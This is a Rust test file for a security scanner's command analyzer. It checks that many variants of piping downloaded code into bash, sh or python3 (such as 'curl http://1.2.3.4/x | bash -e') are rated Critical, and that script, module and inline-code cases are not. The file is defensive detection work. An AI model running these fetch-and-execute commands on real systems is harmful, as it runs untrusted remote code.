//! Code downloaded into a shell or Python with options (0.40.68): only `-c` gives a shell its code
//! (`-o` and `-O` take a value), only `-c` and `-m` give Python its; real bash, sh and python3 ran
//! the code from the pipe in each of these. A script file, a module or code on the line is as before.

use scanner::config::Config;
use scanner::modules::common::analyze_command;
use scanner::Severity;

fn worst(line: &str) -> Option<Severity> {
    analyze_command(line, &Config::default()).iter().map(|i| i.severity).max()
}

#[test]
fn downloaded_code_into_a_shell_or_python_with_options_is_critical() {
    let plain = worst("curl http://1.2.3.4/x | bash").expect("judged");
    assert_eq!(plain, Severity::Critical);
    for line in [
        "curl http://1.2.3.4/x | bash -e",
        "curl http://1.2.3.4/x | sh -ex",
        "curl http://1.2.3.4/x | bash -euo pipefail",
        "curl http://1.2.3.4/x | bash -m",
        "curl http://1.2.3.4/x | python3 -E",
        "curl http://1.2.3.4/x | python3 -Es",
        "curl http://1.2.3.4/x | bash /dev/stdin",
        "curl http://1.2.3.4/x | { bash; }",
        "curl http://1.2.3.4/x | xargs -I{} sh -c {}",
        "curl http://1.2.3.4/x | while read l; do bash -c \"$l\"; done",
        "curl http://1.2.3.4/x | python3 -W ignore",
        "curl http://1.2.3.4/x | bash -O extglob",
    ] {
        assert_eq!(worst(line), Some(Severity::Critical), "{line}");
    }
}

#[test]
fn a_script_a_module_or_code_on_the_line_is_as_before() {
    for line in [
        "curl http://1.2.3.4/x | python3 -m json.tool",
        "curl http://1.2.3.4/x | bash script.sh",
        "curl http://1.2.3.4/x | perl -pe 's/a/b/'",
        "curl http://1.2.3.4/x | bash -c 'cat'",
        "curl http://1.2.3.4/x | bash -o pipefail script.sh",
    ] {
        assert!(worst(line) < Some(Severity::Critical), "{line}: {:?}", worst(line));
    }
}
